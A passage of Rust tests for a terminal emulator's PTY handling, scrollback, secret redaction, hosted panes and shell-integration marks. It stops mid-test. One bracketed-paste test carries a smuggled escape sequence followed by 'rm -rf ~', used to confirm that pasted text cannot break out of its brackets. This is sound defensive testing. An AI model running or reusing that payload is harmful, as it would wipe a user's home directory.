    assert_eq!(extract_selection_text(&t, 0, 0, 0, 19), "live-D row");
    assert_eq!(extract_selection_text(&t, -2, 0, -2, 19), "scroll-B row");
    t.scroll_display(alacritty_terminal::grid::Scroll::Delta(2));
    assert_eq!(t.grid().display_offset(), 2);
    assert_eq!(
        extract_selection_text(&t, -2, 0, -2, 19),
        "scroll-B row",
        "absolute lines are scroll-invariant"
    );
    assert_eq!(
        extract_selection_text(&t, -3, 0, 2, 19),
        "scroll-A row\nscroll-B row\nscroll-C row\nlive-D row\nlive-E row\nlive-F row",
        "spanning scrollback into live extracts every line"
    );
}

/// `pair_decorations` pairs prompt/command/exit streams, drops duplicate ends
/// and unfinished commands, preserves decoration ids across mark eviction, and
/// lets a command outlive its own evicted prompt marks (#440).
#[test]
fn pair_decorations_pairs_commands_and_preserves_ids_across_eviction() {
    use crate::shell_integration::OscEvent as E;
    let ms = std::time::Duration::from_millis;

    let marks = [
        (E::PromptStart, -10, 0, None),
        (E::PromptEnd, -10, 5, None),
        (E::CommandStart, -9, 0, None),
        (E::CommandEnd(Some(0)), -7, 0, Some(ms(2400))),
        (E::PromptStart, -7, 0, None),
        (E::PromptEnd, -7, 5, None),
        (E::CommandStart, -6, 0, None),
        (E::CommandEnd(Some(3)), -2, 0, Some(ms(150))),
        (E::PromptStart, -2, 0, None),
    ];
    assert_eq!(
        pair_decorations(&views(&marks)),
        [
            CommandDecoration {
                id: 3,
                line: -10,
                exit: Some(0),
                duration: Some(ms(2400)),
                input: Some((-10, 5)),
                output_start: -9,
                output_end: -7,
                authenticated: true,
            },
            CommandDecoration {
                id: 7,
                line: -7,
                exit: Some(3),
                duration: Some(ms(150)),
                input: Some((-7, 5)),
                output_start: -6,
                output_end: -2,
                authenticated: true,
            },
        ]
    );
    // Duplicate CommandEnd and still-running command.
    let dup = [
        (E::PromptStart, -5, 0, None),
        (E::CommandStart, -5, 0, None),
        (E::CommandEnd(Some(0)), -4, 0, Some(ms(90))),
        (E::CommandEnd(Some(0)), -4, 0, None),
    ];
    assert_eq!(pair_decorations(&views(&dup)).len(), 1);
    let running = [(E::PromptStart, 0, 0, None), (E::CommandStart, 0, 0, None)];
    assert!(pair_decorations(&views(&running)).is_empty());

    // Evicting the oldest command shifts indices while keeping surviving ids (#440).
    let mut stream = Vec::new();
    for line in [-12, -8, -4] {
        stream.extend([
            (E::PromptStart, line, 0, None),
            (E::PromptEnd, line, 2, None),
            (E::CommandStart, line + 1, 0, None),
            (E::CommandEnd(Some(0)), line + 2, 0, None),
        ]);
    }
    let mark_views = views(&stream);
    let before = pair_decorations(&mark_views);
    assert_eq!(before.len(), 3);
    assert!(before[0].id < before[1].id && before[1].id < before[2].id);
    let after = pair_decorations(&mark_views[4..]);
    assert_eq!(after.len(), 2);
    assert_eq!(
        before[1].id, after[0].id,
        "middle survivor shifted to slot 0"
    );
    assert_ne!(
        after[0].id, before[0].id,
        "slot 0 now names a different command"
    );
    let found = after
        .iter()
        .find(|d| d.id == before[2].id)
        .expect("surviving command keeps its id");
    assert_eq!(
        (found.exit, found.output_start, found.output_end),
        (before[2].exit, before[2].output_start, before[2].output_end)
    );
    assert!(
        after.iter().all(|d| d.id != before[0].id),
        "evicted id must never be reused"
    );

    // Per-mark GC can evict a command's prompt marks before the command itself (#440).
    let single = views(&marks[..4]);
    let whole = pair_decorations(&single);
    let survivors: Vec<MarkView> = single.iter().filter(|m| m.line >= -9).cloned().collect();
    assert_eq!(survivors.len(), 2);
    let degraded = pair_decorations(&survivors);
    assert_eq!(degraded.len(), 1);
    assert_eq!(degraded[0].id, whole[0].id);
    assert_eq!(
        (
            degraded[0].exit,
            degraded[0].output_start,
            degraded[0].output_end
        ),
        (whole[0].exit, whole[0].output_start, whole[0].output_end)
    );
    assert_eq!(whole[0].input, Some((-10, 5)));
    assert_eq!(degraded[0].input, None);
    assert_eq!(whole[0].line, -10);
    assert_eq!(degraded[0].line, degraded[0].output_start);
}

/// What a saved session keeps of a pane (#249), read from the end, is row
/// for row what masking the whole scrollback and then cutting gave: wrapped
/// lines, a secret the cut falls inside, blank rows above the cut and under
/// the last output, and an empty pane.
#[test]
fn the_masked_transcript_tail_matches_masking_the_whole_scrollback() {
    let triggers = crate::triggers::TriggerSet::default().with_builtin_redactions();
    let whole = |term: &Term<VoidListener>, keep: usize| {
        let (lines, wraps, _) = grid_rows_wrapped(term);
        let end = lines
            .iter()
            .rposition(|l| !l.trim().is_empty())
            .map_or(0, |i| i + 1);
        let masked = crate::triggers::mask_rows(&lines[..end], &wraps, &triggers);
        masked[end.saturating_sub(keep)..end].to_vec()
    };
    let token = format!("ghp_{}", &"A1b2C3d4E5".repeat(4)[..36]);
    let cases = [
        (20, 5, String::new()),
        (20, 5, String::from("one\r\ntwo\r\n\r\n\r\n")),
        (20, 5, (0..50).map(|i| format!("line {i}\r\n")).collect()),
        (12, 4, format!("a\r\nexport TOKEN={token}\r\nb\r\n")),
        (12, 4, format!("x\r\nexport TOKEN={token}")),
        (
            12,
            4,
            format!("{}\r\n\r\n\r\nafter blanks\r\n\r\n", "w".repeat(30)),
        ),
    ];
    for (cols, rows, out) in cases {
        let mut term = fresh_term(cols, rows);
        feed(&mut term, out.as_bytes());
        for keep in [1, 2, 3, 4, 5, 8, 200] {
            let tail = masked_tail_rows(&term, keep, &triggers);
            assert_eq!(
                tail,
                whole(&term, keep),
                "{cols} columns, keep {keep}: {out:?}"
            );
            assert!(
                tail.iter().all(|row| !row.contains("C3d4")),
                "no part of the token is kept: {tail:?}"
            );
        }
    }
}

// =========================================================================
// Input, lifecycle, rewind, process reaping, hosted panes & settings
// =========================================================================

/// `format_cd_command` quoting/escaping, PTY dirty-flag lifecycle on
/// `write_input`/`change_cwd`, and bracketed-paste ESC stripping.
#[test]
fn pty_input_dirty_flags_bracketed_paste_and_cd_quoting() {
    for (path, want) in [
        ("/tmp/foo", b"\x05x\x15cd '/tmp/foo'\n".as_slice()),
        (
            "/tmp/it's a dir",
            b"\x05x\x15cd '/tmp/it'\\''s a dir'\n".as_slice(),
        ),
        ("/tmp/a b/c d", b"\x05x\x15cd '/tmp/a b/c d'\n".as_slice()),
    ] {
        assert_eq!(
            format_cd_command(std::path::Path::new(path)),
            want,
            "format_cd_command({path:?})"
        );
    }

    let (_tmp, mut term) = quiet_pty();
    assert!(
        term.take_dirty(),
        "first take_dirty must be true so the initial frame renders"
    );
    assert!(
        !term.take_dirty(),
        "second take_dirty without new bytes must be false"
    );

    term.write_input(b"echo hi\r");
    assert!(
        term.take_dirty(),
        "write_input must mark the terminal dirty"
    );

    let target = tempfile::tempdir().unwrap();
    term.change_cwd(target.path());
    assert!(term.take_dirty(), "change_cwd must mark the terminal dirty");
    assert!(
        term.written_bytes_for_test()
            .ends_with(&format_cd_command(target.path())),
        "change_cwd must write the formatted cd command"
    );

    // Bracketed paste strips ESC inside brackets so pasted payloads cannot
    // close their own brackets, and sends raw bytes once the mode turns off.
    term.feed_bytes_for_test(b"prompt \x1b[?1049;2004h");
    term.paste_input(b"ls\x1b[201~rm -rf ~\r");
    let written = term.written_bytes_for_test();
    let expected = b"\x1b[200~ls[201~rm -rf ~\r\x1b[201~";
    assert_eq!(&written[written.len() - expected.len()..], expected);
    term.feed_bytes_for_test(b"\x1b[?2004l");
    term.paste_input(b"x");
    assert!(term.written_bytes_for_test().ends_with(b"\x1b[201~x"));
}

/// `new_running` renders its `▶` header immediately, marks the pane
/// non-pristine, counts advanced bytes until `take_dirty`, and appends the
/// `[Process exited]` footer when the child finishes (#307).
#[test]
fn new_running_header_pending_bytes_and_exit_footer() {
    let tmp = tempfile::tempdir().unwrap();
    let term =
        PtyTerminal::new_running("/bin/echo", &[String::from("croft-probe")], tmp.path()).unwrap();
    assert!(
        !term.is_pristine(),
        "a launched-program pane is doing user work despite having seen no input"
    );
    let snapshot = term.visible_text();
    assert!(
        snapshot.contains("/bin/echo croft-probe"),
        "expected the run command in the header line; got:\n{snapshot}"
    );
    assert!(
        snapshot.starts_with('▶') || snapshot.contains("▶ "),
        "expected a ▶ marker on the header line; got:\n{snapshot}"
    );

    crate::test_budget::await_spawned(
        std::time::Duration::from_millis(1500),
        "/bin/echo to exit and render the exit footer",
        || term.visible_text().contains("[Process exited]"),
    );
    assert!(
        term.peek_pending_bytes() > 0,
        "direct-spawned /bin/echo must advance bytes through the reader thread"
    );
    assert!(
        term.peek_pending_bytes() <= 4096,
        "a one-line echo must stay under the small-update threshold"
    );
    let _ = term.take_dirty();
    assert_eq!(
        term.peek_pending_bytes(),
        0,
        "take_dirty must reset the pending byte accumulator"
    );
}

/// Interactive shells render no one-shot header/footer, stay pristine only
/// until touched by input or a manual rename, and manual names take label
/// precedence.
#[test]
fn pristine_pane_label_and_interactive_shell_banner() {
    assert_eq!(pick_pane_label(Some("server"), "zsh"), "server");
    assert_eq!(pick_pane_label(None, "vim"), "vim");
    assert_eq!(pick_pane_label(None, ""), "");

    let tmp = tempfile::tempdir().unwrap();
    let mut shell = PtyTerminal::new(tmp.path()).unwrap();
    assert!(
        shell.is_pristine(),
        "a freshly spawned shell with no input and no name is pristine"
    );
    std::thread::sleep(std::time::Duration::from_millis(50));
    let snapshot = shell.visible_text();
    assert!(
        !snapshot.contains("▶ ") && !snapshot.contains("[Process exited]"),
        "interactive shell must not render one-shot banner/footer; got:\n{snapshot}"
    );
    shell.write_input(b"echo touched\n");
    assert!(
        !shell.is_pristine(),
        "any input byte permanently clears pristineness"
    );

    let mut named = PtyTerminal::new(tmp.path()).unwrap();
    named.set_manual_name(Some(String::from("srv")));
    assert!(
        !named.is_pristine(),
        "a manual name is user state; the pane must not be replaceable"
    );
    named.set_manual_name(None);
    assert!(
        !named.is_pristine(),
        "a rename latches: clearing the name back must not make the pane replaceable"
    );
}

/// `clear_screen_and_scrollback` wipes grid text, OSC 133 marks, and
/// captured inline images together so stale overlays cannot resurface.
#[test]
fn clear_screen_and_scrollback_wipes_grid_marks_and_images() {
    use crate::shell_integration::OscEvent;
    let dump = |term: &PtyTerminal| {
        let t = term.term.lock();
        let rows = t.screen_lines();
        let cols = t.columns();
        let off = t.grid().display_offset() as i32;
        extract_selection_text(&t, -off, 0, rows as i32 - 1 - off, cols.saturating_sub(1))
    };
    let tmp = tempfile::tempdir().unwrap();
    let mut term = PtyTerminal::new_running(
        "/bin/sh",
        &[
            String::from("-c"),
            String::from("echo CLEAR-PROBE-\"\"XYZ; sleep 30"),
        ],
        tmp.path(),
    )
    .unwrap();
    wait_for_grid(&term, |ls| ls.iter().any(|l| l.contains("CLEAR-PROBE-XYZ")));

    feed_pty(&term, b"\r\n$ ");
    term.push_mark_for_test(OscEvent::PromptStart, 0);
    term.push_mark_for_test(OscEvent::PromptEnd, 2);
    feed_pty(&term, b"cmd\r\nout\r\n");
    term.push_mark_for_test(OscEvent::CommandStart, 0);
    term.push_mark_for_test(OscEvent::CommandEnd(Some(0)), 0);
    term.push_image_for_test(vec![1, 2, 3]);

    assert!(dump(&term).contains("CLEAR-PROBE-XYZ"));
    assert_eq!(pair_decorations(&term.marks_snapshot()).len(), 1);
    assert_eq!(term.pane_images().len(), 1);

    term.clear_screen_and_scrollback();
    assert!(
        !dump(&term).contains("CLEAR-PROBE-XYZ"),
        "clear wipes the screen and scrollback"
    );
    assert!(
        pair_decorations(&term.marks_snapshot()).is_empty(),
        "cleared content keeps no command decorations"
    );
    assert!(
        term.pane_images().is_empty(),
        "a cleared pane keeps no image anchored to erased content"
    );
}

/// OSC 7501: Claude Code reports its status only once the terminal
/// answers the probe. It sends a device-attributes query right behind
/// it, which every terminal answers, so the probe's answer must reach
/// the program FIRST: the first ten bytes it reads back are the answer.
#[test]
fn the_osc_7501_probe_is_answered_ahead_of_the_device_attributes_reply() {
    let tmp = tempfile::tempdir().unwrap();
    let script = r#"stty raw -echo; printf '\033]7501;?\033\\\033[c'; r=$(head -c 10 | od -An -tx1 | tr -d ' \n'); stty sane; printf 'got:%s\n' "$r"; sleep 30"#;
    let term = PtyTerminal::new_running(
        "/bin/sh",
        &[String::from("-c"), String::from(script)],
        tmp.path(),
    )
    .unwrap();
    crate::test_budget::await_spawned(
        crate::test_budget::tests::SHELL_PAINT_BASE,
        "the probe's answer to be read back",
        // Not bare `got:`: the pane's header line echoes the script.
        || term.visible_text().contains("got:1b"),
    );
    assert!(
        term.visible_text().contains("got:1b5d373530313b3f1b5c"),
        "{}",
        term.visible_text()
    );
}

#[test]
fn a_large_write_to_a_child_not_reading_never_blocks_the_caller() {
    let tmp = tempfile::tempdir().unwrap();
    let mut term = PtyTerminal::new_running(
        "/bin/sh",
        &[String::from("-c"), String::from("stty raw -echo; sleep 3")],
        tmp.path(),
    )
    .unwrap();
    let big = vec![b'x'; 1 << 20];
    let started = std::time::Instant::now();
    term.write_input(&big);
    assert!(
        started.elapsed() < std::time::Duration::from_secs(1),
        "the write went to the pane's writer thread, not the caller"
    );
}

/// The real reader thread records both unmarked output (#357) and output
/// arriving before an OSC 133 mark (not just the tail), and closing the pane
/// frees its rewind buffer and budget share immediately (#694).
#[test]
fn reader_thread_records_output_across_osc_marks_and_frees_on_drop() {
    let tmp = tempfile::tempdir().unwrap();
    let mut term = PtyTerminal::new(tmp.path()).unwrap();
    // All needles use `$(..)` so they appear only in command OUTPUT, never
    // in the shell's echoed input line.
    term.write_input(b"echo REWIND_$(echo recorded)\n");
    crate::test_budget::await_spawned(
        std::time::Duration::from_millis(2000),
        "the shell to print the plain needle",
        || term.visible_text().contains("REWIND_recorded"),
    );
    term.write_input(b"printf \"BEFORE_$(echo MARK)\\n\\033]133;C\\007AFTER_$(echo MARK)\\n\"\n");
    crate::test_budget::await_spawned(
        std::time::Duration::from_millis(2000),
        "the shell to print both marked needles",
        || {
            let v = term.visible_text();
            v.contains("BEFORE_MARK") && v.contains("AFTER_MARK")
        },
    );

    let handle = term.rewind().clone();
    {
        let rb = handle.lock().unwrap();
        let (_, frames) = rb.replay_from(u64::MAX);
        let seen: Vec<u8> = frames.iter().flat_map(|f| f.data.clone()).collect();
        let text = String::from_utf8_lossy(&seen);
        assert!(
            text.contains("REWIND_recorded"),
            "the reader thread parsed output without recording it: {} bytes held",
            rb.bytes()
        );
        assert!(
            text.contains("AFTER_MARK"),
            "nothing after mark recorded: {} bytes held",
            rb.bytes()
        );
        assert!(
            text.contains("BEFORE_MARK"),
            "output before the OSC mark was parsed but not recorded: {text:?}"
        );
        assert!(!rb.is_empty());
        assert!(rb.capacity() > 0);
    }

    drop(term);
    let rb = handle.lock().unwrap();
    assert!(rb.is_empty(), "a closed pane kept {} bytes", rb.bytes());
    assert_eq!(rb.capacity(), 0, "a closed pane kept its share");
}

/// Drop must REAP the shell on every path. portable-pty's `kill()` reaps
/// only when the shell dies inside its SIGHUP grace loop; a shell that
/// ignores HUP gets the SIGKILL escalation, which never waits — so every
/// such closed pane left a zombie for the life of the process.
#[test]
fn dropping_a_terminal_reaps_a_hup_ignoring_shell() {
    let tmp = tempfile::tempdir().unwrap();
    let mut term = PtyTerminal::new(tmp.path()).unwrap();
    let pid = term.pid().expect("spawned shell has a pid") as i32;
    term.write_input(b"trap '' HUP; echo TRAP_$(echo armed)\n");
    crate::test_budget::await_spawned(
        std::time::Duration::from_millis(1200),
        "the shell to confirm the HUP trap",
        || term.visible_text().contains("TRAP_armed"),
    );
    drop(term);
    let mut status = 0i32;
    let r = unsafe { libc::waitpid(pid, &mut status, libc::WNOHANG) };
    assert!(
        r < 0,
        "the shell was left as an unreaped zombie (waitpid still found it: r={r})"
    );
}

/// #912: a shell that exits while its pane lives is reaped then, not
/// left a zombie until the pane is dropped, and its exit code goes
/// under its output.
#[test]
fn a_shell_that_exits_is_reaped_and_its_exit_code_shown() {
    let tmp = tempfile::tempdir().unwrap();
    let mut term = PtyTerminal::new(tmp.path()).unwrap();
    let pid = term.pid().expect("spawned shell has a pid") as i32;
    term.write_input(b"exit 3\n");
    let mut code = None;
    crate::test_budget::await_spawned(
        std::time::Duration::from_millis(1500),
        "the pane to notice its shell exited",
        || {
            code = term.poll_exit();
            code.is_some()
        },
    );
    assert_eq!(code, Some(Some(3)));
    assert!(term.has_exited());
    assert_eq!(term.poll_exit(), None, "the exit is reported once");
    let mut status = 0i32;
    let r = unsafe { libc::waitpid(pid, &mut status, libc::WNOHANG) };
    assert!(r < 0, "the exited shell is still a zombie (r={r})");
    assert_eq!(term.pid(), None, "a reaped pid may name another process");
    let text = term.visible_text();
    assert!(
        text.contains("[Process exited with code 3]"),
        "no exit footer:\n{text}"
    );
}

/// Drop must return promptly even when a background job keeps the pty
/// slave open: on Linux the reader's blocked `read` never returns then
/// (no tty revoke like macOS), so joining it would freeze the UI until
/// the job exits. The shutdown pipe is what wakes the reader.
#[test]
fn a_background_job_cannot_stall_a_dropped_pane() {
    let tmp = tempfile::tempdir().unwrap();
    let mut term = PtyTerminal::new(tmp.path()).unwrap();
    term.write_input(b"sleep 30 &\n");
    std::thread::sleep(std::time::Duration::from_millis(1500));
    let (tx, rx) = std::sync::mpsc::channel();
    std::thread::spawn(move || {
        drop(term);
        let _ = tx.send(());
    });
    assert!(
        rx.recv_timeout(std::time::Duration::from_secs(10)).is_ok(),
        "drop hung: the reader never woke while a background job held the pty slave"
    );
}

/// #912: attaching to a hosted pane recovers its OSC 133 token from `PaneInfo`,
/// delivers trailing bytes arriving in the same read as the greeting, and keeps
/// the exit code.
#[test]
fn hosted_pane_greeting_preserves_output_exit_code_and_osc_token() {
    use crate::session_host::{Control, encode_bytes_frame, encode_control_frame};
    use std::io::{Read, Write};
    let tmp = tempfile::tempdir().unwrap();
    let socket = tmp.path().join("pane.sock");
    let listener = std::os::unix::net::UnixListener::bind(&socket).unwrap();
    let expected_tok = String::from("0123456789abcdef0123456789abcdef");
    let tok_for_host = expected_tok.clone();
    let host = std::thread::spawn(move || {
        let (mut conn, _) = listener.accept().unwrap();
        let mut hello = [0u8; 512];
        let _ = conn.read(&mut hello);
        let mut greeting = encode_control_frame(&Control::PaneInfo {
            pid: 4242,
            osc_token: Some(tok_for_host),
        });
        greeting.extend(encode_bytes_frame(b"bye\r\n"));
        greeting.extend(encode_control_frame(&Control::Exit { code: 7 }));
        conn.write_all(&greeting).unwrap();
    });
    let mut link = PaneLink::attach(&socket, 80, 24).unwrap();
    host.join().unwrap();
    assert_eq!(link.osc_token.as_deref(), Some(expected_tok.as_str()));
    let mut out = Vec::new();
    link.reader.read_to_end(&mut out).unwrap();
    assert_eq!(out, b"bye\r\n");
    assert_eq!(link.backend.try_exit(true), Some(Some(7)));
}

#[test]
fn hosted_reader_handles_split_frames_small_reads_and_control_exit() {
    use crate::session_host::{Control, encode_bytes_frame, encode_control_frame};
    use std::io::{Read, Write};
    let tmp = tempfile::tempdir().unwrap();
    let socket = tmp.path().join("split.sock");
    let listener = std::os::unix::net::UnixListener::bind(&socket).unwrap();
    let host = std::thread::spawn(move || {
        let (mut conn, _) = listener.accept().unwrap();
        let mut hello = [0u8; 512];
        let _ = conn.read(&mut hello);
        conn.write_all(&encode_control_frame(&Control::PaneInfo {
            pid: 9001,
            osc_token: None,
        }))
        .unwrap();
        // Send a non-Exit control frame followed by a frame split mid-header
        // and mid-payload, then an Exit frame.
        conn.write_all(&encode_control_frame(&Control::ServerHello {
            version: String::from("0.1.0"),
        }))
        .unwrap();
        let data_frame = encode_bytes_frame(b"hello-world");
        conn.write_all(&data_frame[..3]).unwrap();
        std::thread::sleep(std::time::Duration::from_millis(10));
        conn.write_all(&data_frame[3..8]).unwrap();
        std::thread::sleep(std::time::Duration::from_millis(10));
        conn.write_all(&data_frame[8..]).unwrap();
        let exit_frame = encode_control_frame(&Control::Exit { code: 42 });
        conn.write_all(&exit_frame[..2]).unwrap();
        std::thread::sleep(std::time::Duration::from_millis(10));
        conn.write_all(&exit_frame[2..]).unwrap();
    });

    let mut link = PaneLink::attach(&socket, 80, 24).unwrap();
    let mut got = Vec::new();
    let mut small = [0u8; 3];
    loop {
        match link.reader.read_chunk(&mut small).unwrap() {
            Some(0) => break,
            Some(n) => got.extend_from_slice(&small[..n]),
            None => {}
        }
    }
    host.join().unwrap();
    assert_eq!(got, b"hello-world");
    assert_eq!(link.backend.try_exit(true), Some(Some(42)));
}

/// #2553: a signal that lands while croft waits for a pane host's greeting
/// is not the host's answer. A socket read with a timeout is never
/// restarted, whatever the handler asks, so it failed with "Interrupted
/// system call" and a restore gave the pane a fresh shell. It reads again.
#[test]
fn a_signal_while_waiting_for_the_pane_hosts_greeting_does_not_end_the_attach() {
    use crate::session_host::{Control, encode_control_frame};
    use std::io::{Read, Write};
    extern "C" fn on_usr1(_: libc::c_int) {}
    // SAFETY: sigaction(2) on a zeroed struct; the handler does nothing.
    // SA_RESTART, as croft's own handlers ask: the timed read still fails.
    unsafe {
        let mut action: libc::sigaction = std::mem::zeroed();
        action.sa_sigaction = on_usr1 as *const () as libc::sighandler_t;
        action.sa_flags = libc::SA_RESTART;
        libc::sigaction(libc::SIGUSR1, &action, std::ptr::null_mut());
    }
    let tmp = tempfile::tempdir().unwrap();
    let socket = tmp.path().join("pane.sock");
    let listener = std::os::unix::net::UnixListener::bind(&socket).unwrap();
    let (thread_tx, thread_rx) = std::sync::mpsc::channel();
    let attach_socket = socket.clone();
    let attacher = std::thread::spawn(move || {
        // SAFETY: pthread_self has no preconditions.
        thread_tx.send(unsafe { libc::pthread_self() }).unwrap();
        PaneLink::attach(&attach_socket, 80, 24).map(|link| link.shell_pid)
    });
    let attacher_thread = thread_rx.recv().unwrap();
    let (mut conn, _) = listener.accept().unwrap();
    let mut hello = [0u8; 512];
    let _ = conn.read(&mut hello);
    std::thread::sleep(std::time::Duration::from_millis(100));
    // SAFETY: the attacher thread is alive until it is joined below.
    unsafe { libc::pthread_kill(attacher_thread, libc::SIGUSR1) };
    std::thread::sleep(std::time::Duration::from_millis(100));
    let _ = conn.write_all(&encode_control_frame(&Control::PaneInfo {
        pid: 4242,
        osc_token: None,
    }));
    let pid = attacher.join().unwrap();
    assert_eq!(
        pid.map_err(|e| format!("{e:#}")),
        Ok(Some(4242)),
        "the attach ended on the signal"
    );
}

#[cfg(target_os = "linux")]
#[test]
fn a_hosted_pane_outlives_a_croft_that_never_closed_it() {
    let tmp = tempfile::tempdir().unwrap();
    let (socket, host) = serve_pane(tmp.path(), &["sh"]);
    let mut pane = PtyTerminal::attach_hosted(&socket).unwrap();
    assert_eq!(pane.host_socket(), Some(socket.as_path()));
    let pid = pane.pid().expect("the host names its shell");
    assert_eq!(pane.shell_pid(), Some(pid as i32));
    pane.write_input(b"echo first-$((40+2))\r");
    wait_for_grid(&pane, |l| l.iter().any(|l| l.contains("first-42")));
    // The shell owns its terminal at the prompt, read without a master.
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(4);
    while pane.foreground_pid() != Some(pid as i32) {
        assert!(
            std::time::Instant::now() < deadline,
            "{:?}",
            pane.foreground_pid()
        );
        std::thread::sleep(std::time::Duration::from_millis(20));
    }

    // croft dies without dropping its panes (the OOM killer): the pane
    // is never closed, so its shell must keep running.
    std::mem::forget(pane);
    let mut again = PtyTerminal::attach_hosted(&socket).unwrap();
    assert_eq!(again.pid(), Some(pid), "the same shell");
    wait_for_grid(&again, |l| l.iter().any(|l| l.contains("first-42")));
    again.resize(100, 30);
    again.write_input(b"stty size\r");
    wait_for_grid(&again, |l| l.iter().any(|l| l.trim() == "30 100"));

    // Closing the pane ends the shell and its host.
    drop(again);
    host.join().unwrap().unwrap();
    assert!(!socket.exists());
}

/// #473: the grid must take the new size BEFORE the child hears about it.
///
/// The order is observed, not timed: the child records its size the
/// moment WINCH arrives, and the test holds the grid lock across the
/// whole `resize`. If the ioctl goes out before the grid is resized,
/// the child reports the new size WHILE the lock is held, which the
/// correct order makes impossible however long the wait.
#[test]
fn the_grid_takes_the_new_size_before_the_child_hears_the_winch() {
    let tmp = tempfile::tempdir().unwrap();
    let out = tmp.path().join("winch-size");
    let script = "trap 'stty size > \"$1\"' WINCH; echo trap-armed; while :; do sleep 0.05; done";
    let mut pane = PtyTerminal::new_running(
        "/bin/sh",
        &[
            String::from("-c"),
            String::from(script),
            String::from("sh"),
            out.display().to_string(),
        ],
        tmp.path(),
    )
    .unwrap();
    crate::test_budget::await_spawned(
        std::time::Duration::from_millis(500),
        "the child shell to arm its WINCH trap",
        || pane.visible_text().contains("trap-armed"),
    );
    let grid = pane.grid_lock_for_test();
    let held = grid.lock();
    let window = crate::test_budget::spawn_budget(std::time::Duration::from_millis(150));
    std::thread::scope(|s| {
        s.spawn(|| pane.resize(30, 10));
        std::thread::sleep(window);
        let reported = std::fs::read_to_string(&out).ok();
        // Released BEFORE asserting, or a failure deadlocks the scope.
        drop(held);
        assert!(
            reported.is_none(),
            "the child saw the new size ({:?}) while the grid lock was still held: \
             the pty was resized before the grid",
            reported.map(|s| s.trim().to_string())
        );
    });
    crate::test_budget::await_spawned(
        std::time::Duration::from_millis(500),
        "the child to report the new size once the grid lock was released",
        || std::fs::read_to_string(&out).is_ok_and(|s| s.trim() == "10 30"),
    );
    assert_eq!(
        grid.lock().columns(),
        30,
        "the grid took the new column count"
    );
}

/// The reader lets go of the pane once it is done with the screen: the
/// problem matchers and trigger sends after it read only the output's own
/// lines, and painting or typing must not wait for them.
#[test]
fn the_reader_lets_go_of_the_pane_before_the_problem_matchers_run() {
    let dir = tempfile::tempdir().unwrap();
    let pane = PtyTerminal::new_running(
        "/bin/sh",
        &[
            String::from("-c"),
            String::from("sleep 0.5; echo hello; sleep 30"),
        ],
        dir.path(),
    )
    .unwrap();
    let answers = lock_probe::ask(&pane.grid_lock_for_test());
    let free = answers
        .recv_timeout(crate::test_budget::spawn_budget(
            std::time::Duration::from_secs(5),
        ))
        .expect("the shell's output is read");
    assert!(
        free,
        "the reader still held the pane when it was done with the screen"
    );
}

/// #2905: a new pane reads `config.local.json` from the merged user layers
/// before the App publishes settings, and once the App publishes settings it
/// uses those without re-reading `config.json`.
#[test]
fn new_pane_uses_local_layer_then_published_app_settings() {
    let tmp = tempfile::tempdir().unwrap();
    let transcript: Vec<String> = (0..7000).map(|i| format!("line {i}")).collect();

    // Before publish_pane_settings is called on this thread, a new pane
    // reads the merged user layers including `config.local.json`.
    let local_cfg = tempfile::tempdir().unwrap();
    std::fs::write(
        local_cfg.path().join("config.local.json"),
        r#"{ "terminal_scrollback": 8000 }"#,
    )
    .unwrap();
    let term =
        crate::config_layers::with_user_layers(local_cfg.path(), || PtyTerminal::new(tmp.path()))
            .unwrap();
    term.replay_transcript(&transcript);
    let history = term.term.lock().grid().history_size();
    assert!(
        history > 5000,
        "the pane kept {history} lines, not the local layer's 8000"
    );

    // Once the App publishes settings, a new pane takes them directly
    // instead of re-reading `config.json`.
    let disk_cfg = tempfile::tempdir().unwrap();
    std::fs::write(
        disk_cfg.path().join("config.json"),
        r#"{ "terminal_scrollback": 200 }"#,
    )
    .unwrap();
    let published = crate::prefs::Prefs {
        terminal_scrollback: 8000,
        ..Default::default()
    };
    crate::widgets::terminal::publish_pane_settings(&published);
    let term =
        crate::config_layers::with_user_layers(disk_cfg.path(), || PtyTerminal::new(tmp.path()))
            .unwrap();
    term.replay_transcript(&transcript);
    let history = term.term.lock().grid().history_size();
    assert!(
        history > 5000,
        "the pane kept {history} lines, not the published 8000"
    );
}

// =========================================================================
// Foreground tracking, CWD seed safety & OSC 7 locality security
// =========================================================================

/// #1032: what an adapter asks for wins over a pane's defaults.
#[test]
fn a_debugged_programs_own_environment_wins_over_the_panes() {
    let tmp = tempfile::tempdir().unwrap();
    let env = [
        (String::from("TERM"), None),
        (String::from("COLORTERM"), Some(String::from("mine"))),
        (
            crate::view_ipc::PANE_UID_ENV.to_string(),
            Some(String::from("9")),
        ),
    ];
    let script = format!(
        "echo \"[${{TERM-unset}} $COLORTERM $TERM_PROGRAM ${{{}-none}}]\"; cat",
        crate::view_ipc::PANE_UID_ENV
    );
    let args = [String::from("-c"), script];
    let term = PtyTerminal::new_running_with_env(
        "/usr/bin/env",
        &[&[String::from("sh")], &args[..]].concat(),
        tmp.path(),
        &env,
        None,
    )
    .unwrap();
    let want = format!(
        "[unset mine {} none]",
        crate::iterm2_inline::CROFT_TERM_PROGRAM
    );
    crate::test_budget::await_spawned(
        std::time::Duration::from_millis(750),
        "the program's environment",
        || term.visible_text().contains(&want),
    );
}

/// `foreground_is_shell` flips false while a foreground command owns the tty,
/// and `cwd_seed_is_safe` keeps the startup carve-out (#94) only until a
/// prompt mark arrives or input is written.
#[test]
fn foreground_tracking_and_cwd_seed_safety() {
    let tmp = tempfile::tempdir().unwrap();
    let mut term = PtyTerminal::new(tmp.path()).unwrap();
    let mut waited = 0u32;
    while waited < 4000 && !term.foreground_is_shell() {
        std::thread::sleep(std::time::Duration::from_millis(20));
        waited += 20;
    }
    assert!(
        term.foreground_is_shell(),
        "a shell at its prompt owns the tty foreground group"
    );
    term.write_input(b"sleep 10\n");
    let mut waited = 0u32;
    while waited < 4000 && term.foreground_is_shell() {
        std::thread::sleep(std::time::Duration::from_millis(20));
        waited += 20;
    }
    assert!(
        !term.foreground_is_shell(),
        "while a foreground command owns the tty, cd must not be injected"
    );

    // Startup carve-out ends on first prompt mark.
    let mark_pane = startup_owned_pane(&tmp);
    assert!(
        mark_pane.cwd_seed_is_safe(),
        "untouched startup pane stays seedable"
    );
    mark_pane.push_mark_for_test(crate::shell_integration::OscEvent::PromptStart, 0);
    assert!(
        !mark_pane.cwd_seed_is_safe(),
        "after the first prompt mark, a non-shell foreground group suppresses the seed"
    );

    // A program's pane has no shell to `cd`: its program would read it.
    let program = PtyTerminal::new_running("cat", &[], tmp.path()).unwrap();
    assert!(!program.cwd_seed_is_safe());

    // Startup carve-out also ends on first written input byte.
